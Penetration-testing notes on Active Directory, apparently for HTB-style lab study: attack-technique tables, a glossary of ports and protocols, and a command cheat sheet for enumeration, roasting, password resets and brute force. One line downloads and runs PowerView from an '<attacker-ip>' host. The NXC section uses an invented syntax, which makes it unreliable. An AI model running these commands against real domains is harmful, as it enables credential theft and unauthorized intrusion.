# ACTIVE DIRECTORY METHODOLOGY

# **Active Directory (AD) attack techniques – Master checklist**

Absolutely. Active Directory has a large attack surface, ranging from initial enumeration and credential attacks to Kerberos abuse, delegation, ACL exploitation, AD CS, trusts, lateral movement and domain dominance.

Below is a structured checklist you can add to your penetration-testing notes. I've included the **attack name, what it means, its objective and commonly associated tools**.

This is a broad catalogue of established AD attack techniques, rather than a claim that every possible variant is listed.

## **1. Initial access and account discovery**

| Attack / technique         | Description                                                            | Common tools              |
| -------------------------- | ---------------------------------------------------------------------- | ------------------------- |
| Username Enumeration       | Discover valid domain usernames.                                       | Kerbrute, NXC, LDAPsearch |
| Password Spraying          | Test a small number of passwords across multiple accounts.             | NXC                       |
| Password Brute Force       | Test many passwords against an account.                                | NXC, Hydra                |
| Credential Stuffing        | Test previously exposed credentials.                                   | NXC                       |
| Default Credentials        | Test for unchanged default credentials.                                | NXC                       |
| Anonymous LDAP Enumeration | Retrieve directory information without authentication where permitted. | LDAPsearch                |
| Null Session Enumeration   | Enumerate SMB/RPC information without credentials.                     | NXC, enum4linux-ng        |
| RID Cycling                | Discover domain users and groups by querying relative identifiers.     | Impacket, NXC             |
| AS-REP User Discovery      | Identify accounts with Kerberos preauthentication disabled.            | GetNPUsers, Rubeus        |
| SMB Share Enumeration      | Identify accessible network shares.                                    | NXC, smbclient            |

## **2. Kerberos attacks**

Major AD attack category

| Attack                                       | Description                                                                    | Common tools                  |
| -------------------------------------------- | ------------------------------------------------------------------------------ | ----------------------------- |
| Kerberoasting                                | Obtain service tickets for offline password-strength auditing of SPN accounts. | GetUserSPNs, Rubeus           |
| AS-REP Roasting                              | Obtain AS-REP material from accounts without preauthentication.                | GetNPUsers, Rubeus            |
| Kerberos Username Enumeration                | Identify valid users through Kerberos responses.                               | Kerbrute                      |
| Pass-the-Ticket (PtT)                        | Reuse an obtained Kerberos ticket.                                             | Rubeus, Mimikatz              |
| Overpass-the-Hash                            | Use NTLM hash material to obtain Kerberos authentication.                      | Rubeus, Mimikatz              |
| Pass-the-Key                                 | Authenticate using Kerberos key material.                                      | Rubeus, Impacket              |
| Golden Ticket                                | Forge a TGT using compromised KRBTGT key material.                             | Mimikatz, Rubeus              |
| Silver Ticket                                | Forge a service ticket using a compromised service account key.                | Mimikatz                      |
| Diamond Ticket                               | Modify a legitimately obtained TGT using privileged KRBTGT key material.       | Rubeus                        |
| Sapphire Ticket                              | Advanced forged-ticket technique involving legitimate ticket material.         | Rubeus                        |
| Kerberos Delegation Abuse                    | Abuse delegation configurations to impersonate users.                          | Rubeus, Impacket              |
| Unconstrained Delegation Abuse               | Abuse systems trusted for unconstrained delegation.                            | Rubeus                        |
| Constrained Delegation Abuse                 | Abuse configured service delegation permissions.                               | Rubeus                        |
| Resource-Based Constrained Delegation (RBCD) | Abuse resource-based delegation configurations.                                | Impacket, PowerView, BloodyAD |
| Targeted Kerberoasting                       | Assess service-account exposure through targeted SPN-related operations.       | TargetedKerberoast            |
| Kerberos Encryption Downgrade Exposure       | Identify weak Kerberos encryption configurations.                              | Rubeus, Impacket              |

## **3. Active Directory ACL and permission attacks**

These attacks focus on misconfigured Access Control Entries (ACEs) and excessive permissions.

| Attack / permission | Description                                                             | Common tools          |
| ------------------- | ----------------------------------------------------------------------- | --------------------- |
| GenericAll          | Full control over an AD object.                                         | PowerView, BloodHound |
| GenericWrite        | Modify permitted attributes of an AD object.                            | PowerView, BloodyAD   |
| WriteDACL           | Modify an object's discretionary ACL.                                   | PowerView, BloodHound |
| WriteOwner          | Change ownership of an object.                                          | PowerView, BloodyAD   |
| ForceChangePassword | Reset another user's password without knowing the old password.         | PowerView, BloodyAD   |
| AddMember           | Add members to a group.                                                 | PowerView, BloodyAD   |
| AllExtendedRights   | Abuse excessive extended rights over an object.                         | BloodHound, PowerView |
| WriteProperty       | Modify specific writable object properties.                             | PowerView             |
| DCSync              | Abuse directory replication rights to replicate domain credential data. | Mimikatz, Impacket    |
| AdminSDHolder Abuse | Abuse permissions associated with protected AD accounts and groups.     | PowerView, BloodHound |
| SID History Abuse   | Abuse improperly controlled SID history attributes.                     | Mimikatz, PowerView   |
| GPO Abuse           | Abuse excessive permissions over Group Policy Objects.                  | PowerView, BloodHound |
| OU Delegation Abuse | Abuse excessive delegated permissions on organizational units.          | BloodHound, PowerView |

## **4. Active Directory Certificate Services (AD CS) attacks**

AD CS / Certificate abuse

These attacks exploit misconfigured certificate authorities, certificate templates, enrolment permissions and certificate authentication.

| Attack                    | Description                                                                      | Common tools      |
| ------------------------- | -------------------------------------------------------------------------------- | ----------------- |
| ESC1                      | Misconfigured certificate template allowing dangerous subject specification.     | Certipy           |
| ESC2                      | Template permits overly broad certificate purposes.                              | Certipy           |
| ESC3                      | Certificate Enrollment Agent misconfiguration.                                   | Certipy           |
| ESC4                      | Dangerous permissions over certificate templates.                                | Certipy           |
| ESC5                      | Abuse of vulnerable AD CS infrastructure components and related permissions.     | Certipy           |
| ESC6                      | CA allows requester-supplied SAN information through a vulnerable configuration. | Certipy           |
| ESC7                      | Abuse of dangerous CA management permissions.                                    | Certipy           |
| ESC8                      | NTLM relay against AD CS web enrollment.                                         | Certipy, Impacket |
| ESC9                      | Weak certificate mapping caused by an enrolment configuration.                   | Certipy           |
| ESC10                     | Weak certificate mapping due to registry configuration.                          | Certipy           |
| ESC11                     | NTLM relay against the CA RPC interface.                                         | Certipy           |
| ESC12                     | Abuse of a vulnerable CA private-key protection mechanism.                       | Certipy           |
| ESC13                     | Abuse of certificate issuance policies linked to privileged groups.              | Certipy           |
| ESC14                     | Abuse of weak certificate identity mapping configurations.                       | Certipy           |
| ESC15                     | Vulnerable certificate template schema configuration.                            | Certipy           |
| Certificate Theft         | Unauthorized acquisition of issued certificates and private keys.                | Certipy           |
| Certificate Impersonation | Abuse of a certificate that maps to another AD identity.                         | Certipy           |

## **5. NTLM attacks**

| Attack                  | Description                                                                         | Common tools            |
| ----------------------- | ----------------------------------------------------------------------------------- | ----------------------- |
| Pass-the-Hash (PtH)     | Authenticate using an NTLM password hash instead of the plaintext password.         | Impacket, Mimikatz, NXC |
| NTLM Relay              | Forward captured NTLM authentication to another service.                            | Impacket, Responder     |
| SMB Relay               | Relay NTLM authentication to SMB services.                                          | Impacket, Responder     |
| LDAP Relay              | Relay NTLM authentication to LDAP services.                                         | Impacket                |
| HTTP NTLM Relay         | Relay NTLM authentication to HTTP services.                                         | Impacket                |
| WPAD Abuse              | Exploit insecure Web Proxy Auto-Discovery configurations.                           | Responder               |
| LLMNR Poisoning         | Respond to spoofed LLMNR name-resolution requests.                                  | Responder               |
| NBT-NS Poisoning        | Exploit NetBIOS name-resolution requests.                                           | Responder               |
| IPv6 DNS Takeover       | Abuse insecure IPv6 name-resolution configurations.                                 | mitm6                   |
| NTLM Downgrade Exposure | Exploit weak authentication configurations that permit less secure NTLM mechanisms. | NXC, Impacket           |

## **6. Credential dumping and credential theft**

| Attack                         | Description                                                           | Common tools                      |
| ------------------------------ | --------------------------------------------------------------------- | --------------------------------- |
| LSASS Credential Dumping       | Extract authentication material from LSASS memory.                    | Mimikatz                          |
| SAM Database Dumping           | Obtain local account password hashes from the SAM database.           | Impacket, Mimikatz                |
| SECURITY Hive Extraction       | Examine cached domain logon and LSA secrets.                          | Impacket                          |
| NTDS.dit Extraction            | Obtain the Active Directory database for offline credential auditing. | Impacket, NTDSUtil                |
| LSA Secrets Extraction         | Retrieve stored LSA secrets.                                          | Mimikatz                          |
| Cached Domain Credentials      | Recover cached domain logon material.                                 | Mimikatz                          |
| DPAPI Abuse                    | Access protected Windows credentials and secrets.                     | Mimikatz                          |
| Credential Reuse               | Reuse credentials recovered from one system on another.               | NXC                               |
| Group Policy Password Exposure | Discover legacy exposed passwords in Group Policy Preferences.        | Get-GPPPassword                   |
| LAPS Password Exposure         | Audit unauthorized access to local administrator password attributes. | NXC, Impacket                     |
| Browser Credential Theft       | Recover improperly protected browser credentials.                     | Windows credential auditing tools |

## **7. Delegation attacks**

| Attack                      | Description                                                                 | Common tools          |
| --------------------------- | --------------------------------------------------------------------------- | --------------------- |
| Unconstrained Delegation    | Abuse delegation configurations that permit broad impersonation.            | Rubeus                |
| Constrained Delegation      | Abuse configured service delegation rights.                                 | Rubeus, Impacket      |
| RBCD Abuse                  | Abuse resource-based constrained delegation.                                | BloodyAD, Impacket    |
| Protocol Transition Abuse   | Exploit delegation configurations that permit protocol transition.          | Rubeus                |
| Printer Bug                 | Abuse printer-related RPC behavior to trigger authentication from a system. | SpoolSample           |
| Delegation Misconfiguration | Identify overly permissive delegation configurations.                       | PowerView, BloodHound |

## **8. Domain Controller and replication attacks**

| Attack                             | Description                                                                     | Common tools       |
| ---------------------------------- | ------------------------------------------------------------------------------- | ------------------ |
| DCSync                             | Abuse replication permissions to retrieve domain credential data.               | Mimikatz, Impacket |
| DCShadow                           | Register a rogue domain controller to replicate unauthorized directory changes. | Mimikatz           |
| NTDS.dit Extraction                | Obtain the domain database for offline examination.                             | Impacket           |
| KRBTGT Compromise                  | Compromise the account underpinning Kerberos TGT signing.                       | Mimikatz           |
| Golden Ticket                      | Forge domain-wide Kerberos TGTs.                                                | Mimikatz, Rubeus   |
| Domain Controller Credential Theft | Compromise privileged credentials on a domain controller.                       | Mimikatz           |
| Directory Replication Abuse        | Abuse excessive directory replication permissions.                              | Impacket           |

## **9. Group Policy attacks**

| Attack                   | Description                                                             | Common tools   |
| ------------------------ | ----------------------------------------------------------------------- | -------------- |
| GPO Modification         | Abuse permissions to modify Group Policy Objects.                       | PowerView      |
| GPO Privilege Escalation | Exploit policies that grant excessive privileges to users or computers. | BloodHound     |
| GPP Password Exposure    | Recover legacy passwords stored in Group Policy Preferences.            | Impacket       |
| Startup Script Abuse     | Abuse writable Group Policy startup scripts.                            | PowerView      |
| Logon Script Abuse       | Exploit writable logon scripts.                                         | PowerView      |
| SYSVOL Abuse             | Exploit improperly protected SYSVOL files and scripts.                  | NXC, smbclient |
| GPO Delegation Abuse     | Exploit excessive permissions over GPOs or their links.                 | BloodHound     |

## **10. Trust relationship attacks**

| Attack                            | Description                                                                 | Common tools |
| --------------------------------- | --------------------------------------------------------------------------- | ------------ |
| Child-to-Parent Domain Escalation | Abuse weaknesses in a child domain to gain privileges in its parent domain. | Mimikatz     |
| Parent-to-Child Trust Abuse       | Exploit trust-related weaknesses across domain boundaries.                  | Impacket     |
| Inter-Forest Trust Abuse          | Abuse weak configurations between separate AD forests.                      | PowerView    |
| SID Filtering Abuse               | Exploit improperly configured SID filtering across trusts.                  | Mimikatz     |
| SID History Abuse                 | Abuse historical SIDs to obtain unintended authorization.                   | Mimikatz     |
| Trust Key Compromise              | Abuse compromised trust authentication keys.                                | Mimikatz     |
| External Trust Abuse              | Exploit weak trust relationships between domains.                           | BloodHound   |

## **11. Lateral movement attacks**

| Attack                      | Description                                                             | Common tools         |
| --------------------------- | ----------------------------------------------------------------------- | -------------------- |
| Pass-the-Hash               | Reuse NTLM hash material to authenticate to another system.             | NXC, Impacket        |
| Pass-the-Ticket             | Reuse Kerberos tickets on another system.                               | Rubeus               |
| PsExec Lateral Movement     | Use remote service execution over SMB.                                  | Impacket             |
| WMI Lateral Movement        | Use Windows Management Instrumentation for remote execution.            | Impacket             |
| WinRM Lateral Movement      | Use Windows Remote Management for remote administration.                | Evil-WinRM, NXC      |
| RDP Lateral Movement        | Access remote systems through Remote Desktop.                           | xfreerdp             |
| DCOM Lateral Movement       | Abuse Distributed Component Object Model remote execution capabilities. | Impacket             |
| Remote Scheduled Task Abuse | Abuse scheduled tasks for remote execution.                             | Windows native tools |
| Remote Service Abuse        | Abuse service creation or modification permissions.                     | Impacket             |
| SSH Credential Reuse        | Reuse exposed credentials on domain-connected Linux systems.            | SSH                  |

## **12. Active Directory persistence attacks**

| Attack                       | Description                                                                                    | Common tools               |
| ---------------------------- | ---------------------------------------------------------------------------------------------- | -------------------------- |
| Golden Ticket Persistence    | Maintain domain access using forged TGTs.                                                      | Mimikatz, Rubeus           |
| Silver Ticket Persistence    | Maintain access to specific services using forged service tickets.                             | Mimikatz                   |
| Skeleton Key                 | Modify domain authentication behavior to allow an additional master password.                  | Mimikatz                   |
| AdminSDHolder Persistence    | Abuse protected-object permission inheritance mechanisms.                                      | PowerView                  |
| SID History Persistence      | Maintain unintended privileges through SID history.                                            | Mimikatz                   |
| Rogue Domain Controller      | Introduce an unauthorized domain controller.                                                   | Mimikatz                   |
| Malicious GPO Persistence    | Maintain access through modified Group Policies.                                               | PowerView                  |
| Shadow Credentials           | Abuse the `msDS-KeyCredentialLink` attribute to establish alternative authentication material. | Certipy, Whisker, BloodyAD |
| Computer Account Persistence | Abuse improperly controlled computer accounts.                                                 | PowerMad                   |
| Malicious Service Accounts   | Maintain access through compromised service identities.                                        | PowerView                  |

## **13. Computer account and machine account attacks**

| Attack                                     | Description                                                            | Common tools          |
| ------------------------------------------ | ---------------------------------------------------------------------- | --------------------- |
| MachineAccountQuota Abuse                  | Abuse permissions allowing ordinary users to create computer accounts. | PowerMad              |
| RBCD                                       | Abuse resource-based constrained delegation configurations.            | BloodyAD, Impacket    |
| Shadow Credentials                         | Abuse writable key credential attributes.                              | Certipy, Whisker      |
| Computer Account Password Abuse            | Exploit weak machine account credential management.                    | Impacket              |
| Machine Account Enumeration                | Identify computer objects and their attributes.                        | PowerView, LDAPsearch |
| Resource-Based Delegation Misconfiguration | Identify dangerous computer-object delegation permissions.             | BloodHound            |

## **14. DNS and name-resolution attacks**

| Attack               | Description                                              | Common tools         |
| -------------------- | -------------------------------------------------------- | -------------------- |
| DNS Enumeration      | Discover AD DNS records and domain infrastructure.       | DNSRecon, dig        |
| DNS Zone Transfer    | Retrieve DNS zone information when improperly permitted. | dig, host            |
| DNS Record Poisoning | Abuse weak DNS record management.                        | DNS tools            |
| LLMNR Poisoning      | Exploit local multicast name resolution.                 | Responder            |
| NBT-NS Poisoning     | Exploit NetBIOS name resolution.                         | Responder            |
| WPAD Abuse           | Abuse proxy auto-discovery.                              | Responder            |
| IPv6 DNS Takeover    | Exploit insecure IPv6 DNS configurations.                | mitm6                |
| Dynamic DNS Abuse    | Exploit weak permissions over dynamic DNS records.       | PowerView, DNS tools |

## **15. Other Windows and AD-related vulnerabilities**

These are not exclusively AD attacks, but they commonly appear in Windows domain penetration tests.

| Attack                            | Description                                                 | Common tools            |
| --------------------------------- | ----------------------------------------------------------- | ----------------------- |
| PrintNightmare                    | Exploit vulnerable Windows Print Spooler configurations.    | N/A                     |
| PetitPotam                        | Abuse the MS-EFSRPC authentication coercion vulnerability.  | Impacket-based tools    |
| Shadow Copies Abuse               | Access sensitive data through Volume Shadow Copies.         | Windows native tools    |
| Unquoted Service Paths            | Exploit improperly quoted Windows service executable paths. | PowerUp                 |
| Weak Service Permissions          | Exploit excessive permissions over Windows services.        | PowerUp                 |
| AlwaysInstallElevated             | Abuse insecure Windows Installer policy settings.           | Windows native tools    |
| DLL Hijacking                     | Exploit insecure DLL search paths.                          | Windows analysis tools  |
| SeImpersonatePrivilege Abuse      | Abuse an excessive Windows impersonation privilege.         | PrintSpoofer, GodPotato |
| SeBackupPrivilege Abuse           | Abuse backup privileges to access protected files.          | Windows native tools    |
| SeRestorePrivilege Abuse          | Abuse restore privileges to modify protected files.         | Windows native tools    |
| Unquoted Service Executable Abuse | Exploit ambiguous service executable paths.                 | PowerUp                 |

## **16. Important AD attack concepts to study separately**

These are concepts and techniques that don't always fit neatly into one attack category.

| Concept                      | What to understand                                                                          |
| ---------------------------- | ------------------------------------------------------------------------------------------- |
| BloodHound Attack Paths      | How relationships between users, groups, computers and permissions create escalation paths. |
| Tiered Administration        | How poor separation of privileged accounts creates opportunities for compromise.            |
| Kerberos Encryption Types    | Differences between RC4, AES128 and AES256.                                                 |
| LDAP Signing                 | How LDAP signing protects against certain relay attacks.                                    |
| LDAP Channel Binding         | How channel binding helps protect LDAP authentication.                                      |
| SMB Signing                  | How SMB signing helps prevent relay attacks.                                                |
| Protected Users Group        | How this group restricts certain credential and authentication behaviors.                   |
| Credential Guard             | How Windows protects credential material.                                                   |
| Authentication Policies      | How AD authentication restrictions can reduce attack exposure.                              |
| gMSA Abuse                   | How mismanaged Group Managed Service Accounts can expose service credentials.               |
| AdminSDHolder                | How protected AD objects receive security descriptor protection.                            |
| Privileged Access Management | How to manage privileged identities and reduce credential exposure.                         |

## **17. Master attack-category index**

Here is a condensed checklist you can use to track your learning.

**AD learning progress**

0/101 completed

**1. Initial access and enumeration**

0/6 studied

Username enumeration

Password spraying

Credential stuffing

RID cycling

Anonymous LDAP

SMB enumeration

**2. Kerberos**

0/9 studied

Kerberoasting

AS-REP Roasting

Pass-the-Ticket

Pass-the-Hash / Overpass-the-Hash

Golden Ticket

Silver Ticket

Diamond Ticket

Sapphire Ticket

Delegation abuse

**3. ACL and permissions**

0/9 studied

GenericAll

GenericWrite

WriteDACL

WriteOwner

ForceChangePassword

AddMember

DCSync

AdminSDHolder abuse

GPO abuse

**4. AD CS**

0/15 studied

ESC1

ESC2

ESC3

ESC4

ESC5

ESC6

ESC7

ESC8

ESC9

ESC10

ESC11

ESC12

ESC13

ESC14

ESC15

**5. NTLM**

0/8 studied

Pass-the-Hash

NTLM Relay

SMB Relay

LDAP Relay

LLMNR Poisoning

NBT-NS Poisoning

WPAD Abuse

IPv6 DNS Takeover

**6. Credential attacks**

0/8 studied

LSASS dumping

SAM dumping

NTDS.dit extraction

LSA Secrets

DPAPI abuse

Cached credentials

GPP password exposure

LAPS exposure

**7. Delegation**

0/5 studied

Unconstrained delegation

Constrained delegation

RBCD

Protocol transition

Printer Bug

**8. Domain controller**

0/4 studied

DCSync

DCShadow

KRBTGT compromise

Directory replication abuse

**9. Trusts**

0/5 studied

Child-to-parent escalation

Inter-forest trust abuse

SID filtering abuse

SID History abuse

Trust key compromise

**10. Lateral movement**

0/8 studied

Pass-the-Hash

Pass-the-Ticket

PsExec

WMI

WinRM

RDP

DCOM

Remote services

**11. Persistence**

0/6 studied

Golden Ticket persistence

Silver Ticket persistence

Skeleton Key

Shadow Credentials

Malicious GPO

Rogue DC

**12. Computer accounts**

0/4 studied

MachineAccountQuota abuse

Computer account abuse

Shadow Credentials

RBCD

**13. DNS**

0/7 studied

DNS enumeration

Zone transfer

DNS poisoning

LLMNR

NBT-NS

WPAD

Dynamic DNS abuse

**14. Windows privilege escalation**

0/7 studied

PrintNightmare

PetitPotam

Unquoted service paths

Weak service permissions

AlwaysInstallElevated

SeImpersonatePrivilege

SeBackupPrivilege

Reset progress

## **18. Recommended learning order**

If you're learning AD penetration testing in a lab, I recommend this progression:

1. **Enumeration:** LDAP, SMB, PowerView, BloodHound and NetExec.
2. **Credential attacks:** Username enumeration, password policy assessment, Kerberoasting and AS-REP Roasting.
3. **Kerberos:** Tickets, delegation, Pass-the-Ticket and ticket security.
4. **ACL exploitation:** GenericAll, GenericWrite, WriteDACL and DCSync permissions.
5. **AD CS:** Certificate templates and ESC1–ESC15.
6. **Lateral movement:** SMB, WinRM, WMI and authentication reuse.
7. **Persistence:** Golden Tickets, Shadow Credentials and GPO abuse.
8. **Domain compromise:** Trusts, replication rights and domain controller security.

**My recommendation:** Don't just memorize the attack names. Learn the underlying AD misconfiguration, how to discover it, how to validate it safely, and how to remediate it. That's what makes you effective at both penetration testing and defending Active Directory.

For an authoritative reference, keep [MITRE ATT&CK – Steal or Forge Kerberos Tickets](https://attack.mitre.org/techniques/T1558/?utm_source=chatgpt.com) and [BloodHound documentation](https://bloodhound.specterops.io/?utm_source=chatgpt.com) alongside your notes.


---

### 🔧 **WMI – Windows Management Instrumentation**

* **What it is:** A Microsoft technology for remote management and monitoring of Windows systems.
* **What it does:** Lets administrators gather information (like running processes, disk usage, software installed) and perform actions (like starting services) on remote Windows machines.

---

### 🔗 **RPC – Remote Procedure Call**

* **What it is:** A communication method that allows a program to execute code or functions on another computer.
* **What it does:** Powers many Windows services, like WMI, Active Directory replication, and file sharing, by allowing them to talk over the network.

---

### 📂 **LDAP – Lightweight Directory Access Protocol**

* **What it is:** A protocol used to access and manage directory information.
* **What it does:** It's how computers, applications, and users search for and manage data in Active Directory (like usernames, groups, computers, etc.).

---

### 🧠 **MSSQL – Microsoft SQL Server**

* **What it is:** A database management system developed by Microsoft.
* **What it does:** Stores and manages data. In AD environments, it might be used for applications that rely on databases, like SCCM or internal apps.

---

### 💻 **RDP – Remote Desktop Protocol**

* **What it is:** A Microsoft protocol for remote access to the desktop of another Windows system.
* **What it does:** Allows you to log into and control a remote Windows computer as if you were sitting in front of it.

---

### 🌐 **DNS – Domain Name System**

* **What it is:** The internet’s phonebook that translates names (like `server1.ad.local`) into IP addresses.
* **What it does:** AD depends on DNS to find domain controllers, resolve computer names, and ensure the environment functions correctly.

---

### 📡 **WinRM – Windows Remote Management**

* **What it is:** A Microsoft implementation of a web-based management protocol.
* **What it does:** Used for secure remote management, particularly by PowerShell scripts and automation tools.

---

### 🔐 **Kerberos**

* **What it is:** A secure authentication protocol used by Active Directory.
* **What it does:** Verifies user identities and grants tickets for accessing network resources—like a secure digital passport system.

---


## AD PORTs

Comprehensive list of **common ports used in an Active Directory (AD) environment**, including their associated services and what they are used for:

---

### 🔒 **Authentication & Directory Services**

| **Port** | **Protocol** | **Service**        | **Purpose**                                      |
| -------- | ------------ | ------------------ | ------------------------------------------------ |
| 389      | TCP/UDP      | LDAP               | Directory lookups (standard, unencrypted)        |
| 636      | TCP          | LDAPS              | LDAP over SSL/TLS (secure LDAP)                  |
| 88       | TCP/UDP      | Kerberos           | Authentication (tickets issuance and validation) |
| 464      | TCP/UDP      | Kerberos (kpasswd) | Password changes and resets                      |

---

### 🖥️ **Domain Controllers Communication**

| **Port**   | **Protocol** | **Service**         | **Purpose**                                                              |
| ---------- | ------------ | ------------------- | ------------------------------------------------------------------------ |
| 445        | TCP          | SMB/CIFS            | File sharing, Group Policy distribution, SYSVOL and NetLogon shares      |
| 135        | TCP          | RPC Endpoint Mapper | Used by clients to locate dynamic RPC ports                              |
| 1024–65535 | TCP          | RPC (Dynamic)       | Assigned dynamically for services using RPC (e.g., DCOM, AD replication) |
| 139        | TCP          | NetBIOS Session     | Legacy file/printer sharing, NetLogon in older systems                   |

---

### 📤 **Replication & DNS**

| **Port** | **Protocol** | **Service** | **Purpose**                                                          |
| -------- | ------------ | ----------- | -------------------------------------------------------------------- |
| 53       | TCP/UDP      | DNS         | Domain name resolution                                               |
| 445      | TCP          | DFS-R       | Distributed File System Replication                                  |
| 389/636  | TCP          | LDAP/LDAPS  | Also used for AD replication in multi-domain controller environments |

---

### 📨 **Group Policy & Authentication Helpers**

| **Port**    | **Protocol** | **Service**          | **Purpose**                                                  |
| ----------- | ------------ | -------------------- | ------------------------------------------------------------ |
| 3268        | TCP          | Global Catalog       | LDAP queries for multi-domain environments                   |
| 3269        | TCP          | Global Catalog (SSL) | Secure version of GC over LDAPS                              |
| 123         | UDP          | NTP                  | Time synchronization (critical for Kerberos)                 |
| 49152–65535 | TCP          | WMI (RPC Dynamic)    | Windows Management Instrumentation (used in GPO, SCCM, etc.) |

---

### 🧠 **Other Common AD Tools/Services**

| **Port** | **Protocol** | **Service**     | **Purpose**                                        |
| -------- | ------------ | --------------- | -------------------------------------------------- |
| 5985     | TCP          | WinRM           | Remote PowerShell (HTTP)                           |
| 5986     | TCP          | WinRM (HTTPS)   | Secure remote PowerShell                           |
| 9389     | TCP          | AD Web Services | Used by tools like PowerShell for Active Directory |

---

### 🧷 Summary Categories

| **Category**                       | **Ports**              |
| ---------------------------------- | ---------------------- |
| **Core Authentication**            | 88, 464, 389, 636      |
| **Domain Services & File Sharing** | 135, 445, 139          |
| **Replication & GC**               | 389, 636, 3268, 3269   |
| **DNS & Time Sync**                | 53, 123                |
| **Remote Admin / WMI**             | 135, 49152+, 5985/5986 |
| **Misc Tools / Web Services**      | 9389                   |

---


## SMB Enum [port 445, 139]
```
smbmap -H $ip
smbclient -L //$IP/
smbclient -L //$IP/share -c "recurse,ls"
enum4linux -a $IP
smbexec
```
## Resetting SMB password (can log in until password change)
```
smbpass -u user -i 
```

## RPC ENum [port 135]
```
rpcclient -U 'CICADA.htb/' $IP
rpcclient -U '' -N $IP
  enumdomusers
  enumdomgroups
  lookupnames administrator
  lookupsid $SID
  queryuser marko
rpcdump.py
rpcmap.py
```
## NP USERS 
impacket-GetNPUsers -dc-ip $IP -request 'htb.local/' -no-pass
sudo ntpdate $IP
impacket-GetUserSPNs -request -dc-ip $IP dc.htb/SVC_TGS:$password[cpassword]

# Impacket-Changepasswd
# Reset (admin/ForceChangePassword, doesn't need current password)
impacket-changepasswd 'domain.local/newuser@IP' -newpass 'Password123!' -altuser 'domain.local/olduser' -altpass 'oldpass' -reset

# Self-change (you know current password)
impacket-changepasswd 'domain.local/USER@IP' -newpass 'Password123!' -protocol smb-samr   

# For STATUS_PASSWORD_MUST_CHANGE accounts
smbpasswd -r $IP -U 'domain.local/user'   

# Samba-tool onl if samba is joined to the domain
samba-tool user setpassword newuser --newpassword='Password123!' -U 'domain.local/olduser%'oldpass'   

## WinRM [only when we have creds and Webserver Microsoft HTTPAPI]
evil-winrm -i $IP -u $USERNAME -p 'pass'


## GPP Decryption [cpassword, kerberoasting]
gpp-decrypt $password


## KerbRute
kerbrute userenum -d megabank.local /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt --dc $IP

# LDAPSEARCH
```
# Anonymous LDAP enumeration (without credentials)
ldapsearch -x -H ldap://<IP> -b "dc=<domain>,dc=com"
ldapsearch -H ldap://$IP -x -s base namingcontext
ldapsearch -H ldap://$IP -x -b"DC=htb,DC=local" "(objectClass=User)" 'sAMAccountName' | grep sAMAccountName

# LDAP enumeration with credentials
ldapsearch -x -H ldap://<IP> -D "<user>@<domain>" -w "<password>" -b "dc=<domain>,dc=com"
ldapsearch -LLL -H ldap://<IP> -D "<user>@<domain>" -w "<password>" -b "dc=<domain>,dc=com" "(objectClass=*)" | tee ldap_results.txt

```

# Crackmapexec (CME)
```
# Basic enumeration without credentials
crackmapexec smb <IP> --shares
crackmapexec smb <IP> --users

# With credentials
crackmapexec smb <IP> -u "<username>" -p "<password>" --shares
crackmapexec smb <IP> -u "<username>" -p "<password>" --groups
crackmapexec ldap <IP> -u "<username>" -p "<password>" --kdc-host <DC_IP> --asreproast
```

# PowerShell
# PowerView enumeration (Import PowerView.ps1 first)
# Load the script in memory
iex(new-object net.webclient).downloadstring('http://<attacker-ip>/PowerView.ps1')

# Get domain info
Get-NetDomain
Get-NetForest
Get-NetUser | Select Name, SamAccountName
Get-NetComputer | Select Name

# Find group policy objects (GPO)
Get-NetGPO | Select DisplayName

# Kerberoastable users
Get-DomainUser -SPN

# Find writable shares
Find-DomainShare -Verbose

# Group membership enumeration
Get-DomainGroupMember -Identity "<group-name>" | Select MemberName

# BloodHound data collection
Invoke-BloodHound -CollectionMethod All -Verbose

# NetExec (NXC)
```
# Anonymous enumeration
nxc.exe /net:<target_ip> /shares
nxc.exe /net:<target_ip> /sessions

# With credentials
nxc.exe /net:<target_ip> /user:<domain>\<username> /pass:<password> /shares
nxc.exe /net:<target_ip> /user:<domain>\<username> /pass:<password> /sessions
Here is the response in a code preview pane format for easy copying:plaintext
```
# MSSQL

```

- nxc mssql /discover
- nxc mssql /net:<target_ip> /user:<domain>\<username> /pass:<password> /test
- nxc mssql /net:<target_ip> /user:<domain>\<username> /pass:<password> /query:"SELECT @@version"
- nxc mssql /net:<target_ip> /userfile:<userfile_path> /passfile:<passwordfile_path> /bruteforce

SMB
- nxc smb $IP -u '.' -p '' --rid-brute
- nxc smb /net:<target_ip> --shares
- nxc smb $IP -u 'michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --shares
- nxc smb $IP -u 'michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8' --users
- nxc smb /net:<target_ip> /share:<sharename> /user:<domain>\<username> /pass:<password> /list
- nxc smb /net:<target_ip> /share:<sharename> /user:<domain>\<username> /pass:<password> /get:file.txt
- nxc smb /net:<target_ip> /userfile:<userfile_path> /passfile:<passwordfile_path> /bruteforce

FTP

- nxc ftp /net:<target_ip> /anon
- nxc ftp /net:<target_ip> /user:<username> /pass:<password> /list
- nxc ftp /net:<target_ip> /user:<username> /pass:<password> /get:file.txt
- nxc ftp /net:<target_ip> /userfile:<userfile_path> /passfile:<passwordfile_path> /bruteforce

LDAP

- nxc ldap /net:<target_ip> /query
- nxc ldap /net:<target_ip> /user:<username> /pass:<password> /query:"(objectClass=user)"
- nxc ldap /net:<target_ip> /userfile:<userfile_path> /passfile:<passwordfile_path> /bruteforce

RDP

- nxc rdp /net:<target_ip> /check
- nxc rdp /net:<target_ip> /user:<domain>\<username> /pass:<password> /test
- nxc rdp /net:<target_ip> /userfile:<userfile_path> /passfile:<passwordfile_path> /bruteforce

SSH

- nxc ssh /net:<target_ip> /user:<username> /pass:<password> /test
- nxc ssh /net:<target_ip> /user:<username> /pass:<password> /list
- nxc ssh /net:<target_ip> /userfile:<userfile_path> /passfile:<passwordfile_path> /bruteforce

VNC

- nxc vnc /net:<target_ip> /test
- nxc vnc /net:<target_ip> /pass:<password> /test
- nxc vnc /net:<target_ip> /passfile:<passwordfile_path> /bruteforce

WINRM

- nxc winrm /net:<target_ip> /check
- nxc winrm /net:<target_ip> /user:<domain>\<username> /pass:<password> /cmd:"whoami"
- nxc winrm /net:<target_ip> /userfile:<userfile_path> /passfile:<passwordfile_path> /bruteforce

WMI

- nxc wmi /net:<target_ip> /user:<domain>\<username> /pass:<password> /query:"SELECT * FROM Win32_OperatingSystem"
- nxc wmi /net:<target_ip> /user:<domain>\<username> /pass:<password> /exec:"cmd.exe /c whoami"
